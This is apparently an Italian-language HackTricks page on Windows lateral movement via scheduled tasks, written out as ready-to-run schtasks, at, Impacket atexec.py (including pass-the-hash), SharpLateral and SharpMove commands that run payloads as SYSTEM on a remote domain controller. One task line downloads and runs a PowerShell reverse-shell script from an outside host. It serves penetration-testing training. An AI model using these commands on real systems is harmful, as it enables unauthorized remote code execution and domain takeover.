# AtExec / SchtasksExec

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="how-it-works"></span>Come funziona

Con accesso amministrativo a un host Windows, un operatore può creare e avviare un'attività pianificata da remoto. L'opzione `/S` seleziona l'host remoto, `/U` e `/P` forniscono le credenziali necessarie per creare l'attività, se richieste, e `/RU` seleziona l'account con cui viene eseguita l'attività. Il comando specificato con `/TR` deve essere presente nel sistema remoto.<sup>[[1]](#references)</sup>

Anche il vecchio comando `at` può pianificare un comando su un host remoto quando il servizio Schedule è in esecuzione. Esegue le attività pianificate con l'account del servizio, che spesso è `SYSTEM`:<sup>[[5]](#references)</sup>

```cmd
at \\victim 23:00 shutdown -r
```

Crea l'attività e poi avviala:

```bash
schtasks /create /S <VICTIM> /TN <TASK_NAME> /TR C:\path\executable.exe /SC ONCE /ST 23:00 /RU SYSTEM
schtasks /run /S <VICTIM> /TN <TASK_NAME>
```

Ad esempio:

```bash
schtasks /create /S dcorp-dc.domain.local /SC ONCE /ST 23:00 /RU SYSTEM /TN MyNewTask /TR C:\Windows\Temp\payload.exe
schtasks /run /S dcorp-dc.domain.local /TN MyNewTask
```

Per un'attività settimanale ricorrente, usa una pianificazione settimanale valida e specifica esplicitamente il giorno:

```cmd
schtasks /create /S dcorp-dc.domain.local /SC WEEKLY /D MON /ST 23:00 /RU SYSTEM /TN MyWeeklyTask /TR C:\Windows\Temp\payload.exe
schtasks /run /S dcorp-dc.domain.local /TN MyWeeklyTask
```

Un'azione dell'attività può anche richiamare direttamente PowerShell. Il seguente esempio di laboratorio scarica ed esegue uno script; ospita il payload solo su infrastrutture autorizzate per la valutazione:

```cmd
schtasks /create /S dcorp-dc.domain.local /SC ONCE /ST 23:00 /RU SYSTEM /TN MyNewTask /TR "powershell.exe -NoProfile -Command \"IEX (New-Object Net.WebClient).DownloadString('http://192.0.2.10/InvokePowerShellTcp.ps1')\""
schtasks /run /S dcorp-dc.domain.local /TN MyNewTask
```

`atexec.py` di Impacket automatizza l'esecuzione di comandi remoti tramite il servizio Utilità di pianificazione e supporta l'autenticazione con password, hash NTLM o Kerberos.<sup>[[2]](#references)</sup>

```bash
atexec.py 'DOMAIN'/'USER':'PASSWORD'@'target_ip' whoami
```

### <span class="translation-source-anchor" id="impacket-atexec-via-smb"></span>Impacket `atexec` tramite SMB

Esegui comandi tramite l'Utilità di pianificazione (usando _\pipe\atsvc_ via SMB).\
In **kali** si trova in /usr/share/doc/python3-impacket/examples/

```bash
./atexec.py [[domain/]username[:password]@]<targetName or address> "command"
./atexec.py -hashes <LM:NT> administrator@10.10.10.175 "whoami"
```

### <span class="translation-source-anchor" id="sharplateral-and-sharpmove"></span>SharpLateral e SharpMove

SharpLateral offre un metodo di esecuzione tramite attività pianificate:<sup>[[3]](#references)</sup>

```bash
SharpLateral schedule HOSTNAME C:\Users\Administrator\Desktop\malware.exe TaskName
```

SharpMove offre un'altra implementazione dell'Utilità di pianificazione:<sup>[[4]](#references)</sup>

```bash
SharpMove.exe action=taskscheduler computername=remote.host.local command="C:\windows\temp\payload.exe" taskname=Debug amsi=true username=domain\\user password=password
```

Ulteriori informazioni sull'[**uso di schtasks con i silver ticket sono disponibili qui**](../active-directory-methodology/silver-ticket.md#host).

Rimuovi le attività di test dopo l'uso:

```bash
schtasks /delete /S <VICTIM> /TN <TASK_NAME> /F
```

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [Microsoft Learn - creazione di schtasks](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/schtasks-create)
- [2] [Fortra Impacket - atexec.py](https://github.com/fortra/impacket/blob/master/examples/atexec.py)
- [3] [SharpLateral](https://github.com/mertdas/SharpLateral)
- [4] [SharpMove](https://github.com/0xthirteen/SharpMove)
- [5] [Microsoft Learn - comando `at`](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/at)

{{#include ../../banners/hacktricks-training.md}}
